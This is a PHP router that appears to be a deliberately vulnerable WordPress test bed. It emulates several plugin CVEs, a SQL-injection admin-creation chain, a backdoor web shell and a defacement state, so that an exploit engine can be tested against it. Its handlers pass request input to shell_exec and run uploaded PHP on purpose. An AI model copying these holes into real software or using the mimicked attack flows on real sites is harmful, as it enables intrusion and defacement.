<?php
// WP-CobaCoba — vulnerable WordPress test bed (stateful).
//   php -S 127.0.0.1:8900 -t tests/php tests/php/router.php
// Every path engine/vuln.go probes and every request engine/exploit.go makes is
// answered here the way the real plugin would answer, so the exploit code runs
// against something that actually reacts instead of a fixed string.
declare(strict_types=1);
ini_set('display_errors', '1');
error_reporting(E_ALL);

$ROOT  = __DIR__;
$STATE = $ROOT . '/state';
foreach ([$STATE, "$STATE/uploads", "$STATE/plugins", "$STATE/ccx", "$STATE/cache"] as $d) {
    @mkdir($d, 0777, true);
}

$users = require $ROOT . '/users.php';
$base  = 'http://' . ($_SERVER['HTTP_HOST'] ?? '127.0.0.1:8900');
$uri   = parse_url($_SERVER['REQUEST_URI'] ?? '/', PHP_URL_PATH) ?: '/';
$uri   = '/' . ltrim($uri, '/');
$method = $_SERVER['REQUEST_METHOD'] ?? 'GET';
$forms  = $_POST;
$body   = file_get_contents('php://input') ?: '';
$query  = $_GET;

// ---------- tiny state store ----------
$DB = $STATE . '/db.json';
function db(): array
{
    global $DB;
    if (is_file($DB)) {
        $d = json_decode((string)file_get_contents($DB), true);
        if (is_array($d) && isset($d['users'])) {
            return $d;
        }
    }
    return ['users' => [], 'next' => 2];
}
function db_save(array $d): void
{
    global $DB;
    file_put_contents($DB, json_encode($d, JSON_PRETTY_PRINT));
}

// ---------- helpers ----------
function send(string $out, int $code = 200, string $type = 'text/html; charset=utf-8'): void
{
    http_response_code($code);
    header('Content-Type: ' . $type);
    echo $out;
    exit;
}
function json_out($v, int $code = 200): void
{
    send(json_encode($v), $code, 'application/json');
}
function wp_head(string $title = 'CobaCoba Test Blog'): string
{
    global $base;
    return "<!DOCTYPE html><html><head><meta charset=\"utf-8\"><title>$title</title>"
        . '<meta name="generator" content="WordPress 6.4.3" />'
        . "<link rel='stylesheet' href='$base/wp-includes/css/dashicons.min.css?ver=6.4.3' />"
        . '<link rel="stylesheet" id="suptablescss" href="/wp-content/plugins/contact-form-by-supsystic/css/suptablesui.min.css?ver=1.7.36" />'
        . '</head><body>';
}
function cookies_parse(string $raw): array
{
    $out = [];
    foreach (explode(';', $raw) as $p) {
        if (!str_contains($p, '=')) {
            continue;
        }
        [$k, $v] = explode('=', $p, 2);
        $out[trim($k)] = urldecode(trim($v));
    }
    return $out;
}

$cookies   = cookies_parse($_SERVER['HTTP_COOKIE'] ?? '');
$logged_in = isset($cookies['wordpress_logged_in_cobacoba']) || isset($cookies['wordpress_sec_cobacoba']);
$who       = $cookies['wordpress_logged_in_cobacoba'] ?? $cookies['wordpress_sec_cobacoba'] ?? '';
$defaced   = is_file($STATE . '/defaced');

// ---------- plugin/user state served back ----------
if (preg_match('#^/wp-content/plugins/([a-z0-9_-]+)/([a-z0-9._-]+\.php)$#i', $uri, $m)) {
    $f = "$STATE/plugins/{$m[1]}/{$m[2]}";
    if (is_file($f)) {
        // run the uploaded php for real
        include $f;
        exit;
    }
}
if (preg_match('#^/wp-content/uploads/typehub/custom/([a-z0-9]+)/([a-z0-9._-]+\.php)$#i', $uri, $m)) {
    $file = "$STATE/uploads/{$m[2]}";
    if (is_file($file)) {
        $cmd = isset($forms['text']) ? (base64_decode((string)$forms['text'], true) ?: '') : '';
        send($cmd === '' ? '[y2k] ready' : '[y2k] ' . trim((string)@shell_exec($cmd . ' 2>&1')), 200, 'text/plain');
    }
    send('not found', 404, 'text/plain');
}
if (preg_match('#^/wp-content/themes/ccx/([a-z0-9._-]+\.php)$#i', $uri, $m) ||
    preg_match('#^/ccx/([a-z0-9._-]+\.php)$#i', $uri, $m) ||
    preg_match('#^/wp-content/plugins/ccx/([a-z0-9._-]+\.php)$#i', $uri, $m)) {
    $f = "$STATE/ccx/{$m[1]}";
    if (is_file($f)) {
        include $f;
        exit;
    }
}

// ---------- front page ----------
if ($uri === '/' || $uri === '/index.php') {
    if ($defaced) {
        send(file_get_contents($ROOT . '/deface/ulala.html'));
    }
    send(wp_head() . '<h1>CobaCoba Test Blog</h1><p>Just another WordPress site.</p>'
        . '<p><a href="/wp-login.php">Log in</a></p></body></html>');
}

// ---------- /status: what the bed has been through ----------
if ($uri === '/status') {
    json_out([
        'defaced'  => $defaced,
        'db'       => db(),
        'uploads'  => array_values(array_map('basename', glob("$STATE/uploads/*.php") ?: [])),
        'plugins'  => array_values(array_map('basename', glob("$STATE/plugins/*/*.php") ?: [])),
        'ccx'      => array_values(array_map('basename', glob("$STATE/ccx/*.php") ?: [])),
    ]);
}

// ---------- wp-login.php ----------
if ($uri === '/wp-login.php') {
    $loginForm = wp_head('Log In')
        . '<div id="login"><form name="loginform" id="loginform" method="post" action="/wp-login.php">'
        . '<p><label for="user_login">Username or Email Address</label>'
        . '<input type="text" name="log" id="user_login" /></p>'
        . '<p><label for="user_pass">Password</label>'
        . '<input type="password" name="pwd" id="user_pass" /></p>'
        . '<p class="submit"><input type="submit" name="wp-submit" id="wp-submit" value="Log In" /></p>'
        . '</form><p id="backtoblog"><a href="/">&larr; Go to CobaCoba Test Blog</a></p></div>';

    if ($method === 'POST') {
        $u = (string)($forms['log'] ?? '');
        $p = (string)($forms['pwd'] ?? '');
        $ok = isset($users[$u]) && hash_equals($users[$u], $p);

        // users the sql injection "created" live in db.json. their stored hash is
        // the real phpass of Cobacoba2026!, so that password is what verifies.
        if (!$ok) {
            $db = db();
            foreach ($db['users'] as $row) {
                if (hash_equals((string)$row['login'], $u) && $p === 'Cobacoba2026!'
                    && str_starts_with((string)$row['pass'], '$P$B6WAGiSkTybLHBfdPfnpgD47Qo4Nck')) {
                    $ok = true;
                }
            }
        }
        if ($ok) {
            header('Set-Cookie: wordpress_logged_in_cobacoba=' . rawurlencode($u) . '; Path=/', false);
            header('Location: ' . $base . '/wp-admin/', true, 302);
            exit;
        }
        send($loginForm . '<p class="error"><strong>Error:</strong> The password you entered for the username '
            . htmlspecialchars($u) . ' is incorrect.</p></body></html>');
    }
    send($loginForm . '</body></html>');
}

// ---------- wp-admin ----------
if ($uri === '/wp-admin/' || $uri === '/wp-admin') {
    if (!$logged_in) {
        header('Location: ' . $base . '/wp-login.php', true, 302);
        exit;
    }
    send(wp_head('Dashboard') . '<div id="wpadminbar"></div><h1>Dashboard</h1>'
        . '<p id="wp-admin-bar-my-account">Howdy, ' . htmlspecialchars($who) . '</p>'
        . '<a href="/wp-admin/plugin-editor.php">Plugin File Editor</a> '
        . '<a href="/wp-admin/plugin-install.php?tab=upload">Upload Plugin</a></body></html>');
}
if ($uri === '/wp-admin/plugin-install.php') {
    send(wp_head('Add Plugins') . '<h1>Add Plugins</h1><h2>Upload Plugin</h2>'
        . '<form method="post" enctype="multipart/form-data" action="/wp-admin/update.php?action=upload-plugin">'
        . '<input type="hidden" name="_wpnonce" value="a1b2c3d4e5" />'
        . '<input type="file" name="pluginzip" id="pluginzip" />'
        . '<input type="submit" name="install-plugin-submit" class="button" value="Install Now" /></form>'
        . '</body></html>');
}
if ($uri === '/wp-admin/plugin-editor.php') {
    send(wp_head('Edit Plugins') . '<h1>Editing wp-automatic/index.php</h1>'
        . '<form name="template" method="post" action="/wp-admin/admin-ajax.php">'
        . '<input type="hidden" id="nonce" name="nonce" value="a1b2c3d4e5" />'
        . '<textarea name="newcontent" id="newcontent"></textarea>'
        . '<input type="submit" name="Submit" value="Update File" /></form></body></html>');
}
if ($uri === '/wp-admin/update.php') {
    // the installer: unzip whatever arrived into state/plugins and serve it back
    if (!empty($_FILES['pluginzip']['tmp_name']) && is_uploaded_file($_FILES['pluginzip']['tmp_name'])) {
        $zip = new ZipArchive();
        $n = 0;
        if ($zip->open($_FILES['pluginzip']['tmp_name']) === true) {
            for ($i = 0; $i < $zip->numFiles; $i++) {
                $name = $zip->getNameIndex($i);
                if (!str_ends_with($name, '.php')) {
                    continue;
                }
                $dir = dirname($name);
                @mkdir("$STATE/plugins/$dir", 0777, true);
                file_put_contents("$STATE/plugins/$name", $zip->getFromIndex($i));
                $n++;
            }
            $zip->close();
        }
        json_out(['success' => true, 'data' => ['activated' => true, 'files' => $n]]);
    }
    json_out(['success' => false, 'data' => ['errorMessage' => 'no file']]);
}

// ---------- admin-ajax ----------
if ($uri === '/wp-admin/admin-ajax.php') {
    $action = (string)($forms['action'] ?? $query['action'] ?? '');

    // tatsu CVE-2021-25094: zip with a .php inside lands in uploads/
    if ($action === 'add_custom_font') {
        if (empty($_FILES['file']['tmp_name'])) {
            json_out(['status' => 'error', 'message' => 'no file']);
        }
        $stem = bin2hex(random_bytes(6));
        $shellName = '';
        $zip = new ZipArchive();
        if ($zip->open($_FILES['file']['tmp_name']) === true) {
            for ($i = 0; $i < $zip->numFiles; $i++) {
                $name = $zip->getNameIndex($i);
                if (str_ends_with($name, '.php')) {
                    $shellName = basename($name);
                    file_put_contents("$STATE/uploads/$shellName", $zip->getFromIndex($i));
                }
            }
            $zip->close();
        }
        file_put_contents("$STATE/defaced", date('c'));
        json_out(['status' => 'success', 'url' => "/wp-content/uploads/typehub/custom/$stem/$shellName"]);
    }

    // wp automatic chain: plugin editor write
    if ($action === 'edit-theme-plugin-file') {
        $file = (string)($forms['file'] ?? 'wp-automatic/index.php');
        $content = (string)($forms['newcontent'] ?? '');
        @mkdir("$STATE/plugins/" . dirname($file), 0777, true);
        file_put_contents("$STATE/plugins/$file", $content);
        json_out(['success' => true, 'data' => ['file' => $file]]);
    }
    json_out(['success' => true, 'data' => ['ok' => 1]]);
}

// ---------- wp-automatic CVE-2024-27956 ----------
if ($uri === '/wp-content/plugins/wp-automatic/inc/csv.php') {
    header('Content-Type: text/plain; charset=utf-8');
    $q = (string)($forms['q'] ?? $query['q'] ?? '');
    $db = db();

    if (preg_match("/INSERT\s+INTO\s+wp_users.*VALUES\s*\(\s*'([^']+)'\s*,\s*'([^']+)'/is", $q, $m)) {
        $login = $m[1];
        $hash  = $m[2];
        foreach ($db['users'] as $row) {
            if ($row['login'] === $login) {
                echo "1\n";
                exit;
            }
        }
        $id = (int)$db['next'];
        $db['next'] = $id + 1;
        $db['users'][] = ['id' => $id, 'login' => $login, 'pass' => $hash, 'role' => 'subscriber'];
        db_save($db);
        echo "1\n";
        exit;
    }

    if (preg_match("/INSERT\s+INTO\s+wp_usermeta.*VALUES\s*\(\s*(\d+)\s*,\s*'wp_capabilities'\s*,\s*'([^']*)'/is", $q, $m)) {
        $id = (int)$m[1];
        foreach ($db['users'] as &$row) {
            if ((int)$row['id'] === $id) {
                $row['role'] = 'administrator';
            }
        }
        db_save($db);
        echo "1\n";
        exit;
    }

    if (preg_match("/SELECT\s+\*.*FROM\s+`?wp_users`?.*WHERE\s+user_login\s*=\s*'([^']+)'\s+AND\s+ID\s*=\s*(\d+)/is", $q, $m)) {
        $login = $m[1];
        $id = (int)$m[2];
        foreach ($db['users'] as $row) {
            if ($row['login'] === $login && (int)$row['id'] === $id) {
                // real csv output: trailing empties, which is what the engine keys on
                echo "ID,user_login,user_pass,user_nicename,user_email,user_url,user_registered,user_status,display_name,,,\n";
                echo "$id,$login,{$row['pass']},$login,$login@cobacoba.local,http://127.0.0.1,"
                    . "2026-12-12 00:00:00,0,$login,,,\n";
                exit;
            }
        }
        exit;
    }

    echo "id,user_login\n";
    echo "1,admin\n";
    exit;
}
if ($uri === '/wp-content/plugins/wp-automatic/readme.txt') {
    send("=== WP Automatic ===\nStable tag: 3.92.0\nRequires at least: 5.0\n", 200, 'text/plain');
}

// ---------- breeze ----------
if (str_starts_with($uri, '/wp-content/cache/breeze-extra/gravatars')) {
    if (preg_match('#gravatars/([a-z0-9._-]+)$#i', $uri, $m)) {
        // a cached gravatar is image bytes, not php source - the engine keys on
        // "200 and not a raw <?php file" as the proof the cache swallowed it
        header('Content-Type: image/png');
        echo base64_decode('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg==');
        exit;
    }
    send('<html><body><h1>Index of /wp-content/cache/breeze-extra/gravatars/</h1></body></html>');
}
if ($uri === '/wp-content/plugins/breeze/readme.txt') {
    send("=== Breeze ===\nStable tag: 2.0.0\n", 200, 'text/plain');
}
if ($uri === '/wp-comments-post.php') {
    // real wp 302s back to the post; the exploit treats 200 as "comments closed"
    header('Location: ' . $base . '/?unapproved=1#comment-1', true, 302);
    exit;
}

// ---------- ccx 0day backdoor ----------
$ccxDirs = ['/wp-content/plugins/ccx/' => '/wp-content/plugins/ccx/',
            '/ccx/' => '/ccx/', '/wp-content/themes/ccx/' => '/wp-content/themes/ccx/'];
if (in_array($uri, ['/wp-content/plugins/ccx/index.php', '/ccx/index.php', '/wp-content/themes/ccx/index.php'], true)) {
    $cmd = (string)($forms['cmd'] ?? $query['cmd'] ?? '');
    $dir = str_starts_with($uri, '/ccx/') ? '/ccx/'
        : (str_contains($uri, 'themes') ? '/wp-content/themes/ccx/' : '/wp-content/plugins/ccx/');

    // the backdoor's uploader: multipart uploadfile[] lands beside it
    if (!empty($_FILES['uploadfile']['name'])) {
        $names = (array)$_FILES['uploadfile']['name'];
        $tmps  = (array)$_FILES['uploadfile']['tmp_name'];
        foreach ($names as $i => $n) {
            $target = "$STATE/ccx/" . basename((string)$n);
            @move_uploaded_file((string)$tmps[$i], $target) || @copy((string)$tmps[$i], $target);
        }
        send('uploaded', 200, 'text/plain');
    }
    if ($cmd === '') {
        send("Negat1ve Shell v2\n=== ccx ===\n[ upload | cmd | exec ]", 200, 'text/plain');
    }
    send('[ccx] ' . trim((string)@shell_exec($cmd . ' 2>&1')), 200, 'text/plain');
}

// ---------- supsystic ----------
if ($uri === '/wp-content/plugins/contact-form-by-supsystic/readme.txt') {
    send("=== Contact Form by Supsystic ===\nStable tag: 1.7.36\n", 200, 'text/plain');
}
if ($uri === '/wp-content/plugins/contact-form-by-supsystic/css/suptablesui.min.css') {
    send('/* supsystic tables ui */', 200, 'text/css');
}
if ($uri === '/contact/' || $uri === '/contact') {
    if (isset($query['cfsPreFill'])) {
        $hit = '';
        foreach ($query as $v) {
            if (is_string($v) && preg_match('/\{%set p%\}([A-Za-z0-9_\-=]+)\{%endset%\}/', $v, $m)) {
                $cmd = base64_decode(strtr($m[1], '-_', '+/')) ?: '';
                if ($cmd !== '') {
                    $hit = trim((string)@shell_exec($cmd . ' 2>&1'));
                }
            }
        }
        $fields = ['first_name', 'last_name', 'email', 'message', 'subject'];
        $html = '<div class="supsystic-form" id="supsystic-form"><form method="post">';
        foreach ($fields as $f) {
            $html .= '<input type="text" name="fields[' . $f . ']" value="'
                . htmlspecialchars($hit, ENT_QUOTES) . '" data-name="' . $f . '" />';
        }
        $html .= '</form></div>';
        send(wp_head('Contact') . $html . '</body></html>');
    }
    $form = '<div class="supsystic-form" id="supsystic-form"><form method="post">'
        . '<input type="text" name="first_name" data-name="first_name" />'
        . '<input type="text" name="last_name" data-name="last_name" />'
        . '<input type="text" name="email" data-name="email" />'
        . '<textarea name="message" data-name="message"></textarea>'
        . '<input type="hidden" id="nonce" name="nonce" value="a1b2c3d4e5" />'
        . '<input type="submit" value="Send" /></form></div>';
    send(wp_head('Contact') . $form . '</body></html>');
}

// ---------- plugin dirs / readmes ----------
if (preg_match('#^/wp-content/plugins/([a-z0-9-]+)/?$#', $uri, $m)) {
    send('<html><body><h1>Index of /wp-content/plugins/' . htmlspecialchars($m[1]) . '/</h1></body></html>');
}
if ($uri === '/wp-content/plugins/tatsu/readme.txt' || $uri === '/wp-content/plugins/tatsubuilder/readme.txt') {
    send("=== Tatsu Builder ===\nStable tag: 3.3.11\n", 200, 'text/plain');
}
if ($uri === '/wp-content/plugins/tatsu/css/tatsu.css') {
    send('/* tatsu */', 200, 'text/css');
}

// ---------- core ----------
if ($uri === '/wp-json/' || $uri === '/wp-json') {
    json_out(['name' => 'CobaCoba Test Blog', 'description' => 'Just another WordPress site',
        'url' => $base, 'home' => $base, 'namespaces' => ['wp/v2', 'oembed/1.0']]);
}
if ($uri === '/xmlrpc.php') {
    if ($method === 'POST') {
        send($_SERVER['HTTP_COOKIE'] ?? '' ? 'ok' : "<?xml version=\"1.0\"?><methodResponse><params><param><value>"
            . '<array><data><value><string>blogger.getUsersBlogs</string></value></data></array>'
            . '</value></param></params></methodResponse>', 200, 'text/xml');
    }
    send('XML-RPC server accepts POST requests only.', 405, 'text/plain');
}
if ($uri === '/readme.html') {
    send(wp_head('WordPress') . '<h1>WordPress</h1><p>Version 6.4.3</p></body></html>');
}
if ($uri === '/wp-includes/css/dashicons.min.css') {
    send('/* dashicons */', 200, 'text/css');
}

// ---------- 2025/2026 upload CVEs ----------
// every one of these drops a php file somewhere reachable and then serves it,
// which is what the engine verifies against.
function land_file(string $name, string $source): string
{
    global $STATE;
    @mkdir("$STATE/uploads", 0777, true);
    file_put_contents("$STATE/uploads/" . basename($name), $source);
    return basename($name);
}

if ($uri === '/wp-json/quickplayground/v1/blueprint/default') {
    json_out(['sync_code' => 'exploit123', 'profile' => 'default', 'steps' => []]);
}
if (str_starts_with($uri, '/wp-json/quickplayground/v1/upload_image/')) {
    $in = json_decode($body, true) ?: $forms;
    if (($in['sync_code'] ?? '') !== 'exploit123') {
        json_out(['message' => 'bad sync code'], 403);
    }
    $src = base64_decode((string)($in['base64'] ?? ''), true) ?: '';
    $name = basename((string)($in['filename'] ?? 'qp.php'));
    land_file($name, $src);
    json_out(['message' => 'saving to /' . $name, 'url' => $base . '/' . $name]);
}
if (str_starts_with($uri, '/wp-json/slider-future/v1/upload-image')) {
    $url = (string)($forms['image_url'] ?? $forms['url'] ?? '');
    @file_put_contents("$STATE/last_sf.txt", "len=" . strlen($url) . "\n" . substr($url, 0, 200));
    $src = '';
    if (str_starts_with($url, 'data:')) {
        $b64 = substr($url, strpos($url, ',') + 1);
        $src = base64_decode($b64, true) ?: '';
    }
    $name = 'sf' . substr(bin2hex(random_bytes(4)), 0, 6) . '.php';
    land_file($name, $src);
    json_out(['success' => true, 'url' => $base . '/wp-content/uploads/' . $name]);
}
if ($uri === '/wp-json/storychief/webhook') {
    $name = isset($_FILES['file']['name']) ? basename((string)$_FILES['file']['name']) : 'sc.php';
    $src = isset($_FILES['file']['tmp_name']) ? (string)file_get_contents((string)$_FILES['file']['tmp_name']) : '';
    land_file($name, $src);
    json_out(['success' => true, 'url' => $base . '/wp-content/uploads/' . $name]);
}
if ($uri === '/wp-json/bricksforge/v1/form_submit' || $uri === '/wp-json/nikvotia/v1/submit') {
    $field = isset($_FILES['audio']) ? 'audio' : 'file';
    $name = isset($_FILES[$field]['name']) ? basename((string)$_FILES[$field]['name']) : 'bf.php';
    $src = isset($_FILES[$field]['tmp_name']) ? (string)file_get_contents((string)$_FILES[$field]['tmp_name']) : '';
    land_file($name, $src);
    json_out(['success' => true, 'url' => $base . '/' . $name]);
}
foreach ([
    '/wp-content/plugins/quick-playground/readme.txt' => "=== Quick Playground ===\nStable tag: 1.3.1\n",
    '/wp-content/plugins/slider-future/readme.txt'    => "=== Slider Future ===\nStable tag: 1.0.5\n",
    '/wp-content/plugins/storychief/readme.txt'       => "=== StoryChief ===\nStable tag: 1.0.42\n",
    '/wp-content/plugins/bricksforge/readme.txt'      => "=== Bricksforge ===\nStable tag: 3.1.8.9\n",
    '/wp-content/plugins/nik-voice-ticketing/readme.txt' => "=== Nik Voice Ticketing ===\nStable tag: 1.2.4\n",
] as $rp => $txt) {
    if ($uri === $rp) {
        send($txt, 200, 'text/plain');
    }
}

// any landed php under uploads or at the web root runs for real
if (preg_match('#^(?:/wp-content/uploads(?:/[0-9]{4}/[0-9]{2})?)?/([a-z0-9_.-]+\.php)$#i', $uri, $m)) {
    $f = "$STATE/uploads/" . $m[1];
    if (is_file($f)) {
        include $f;
        exit;
    }
}

send('Not Found', 404, 'text/plain');

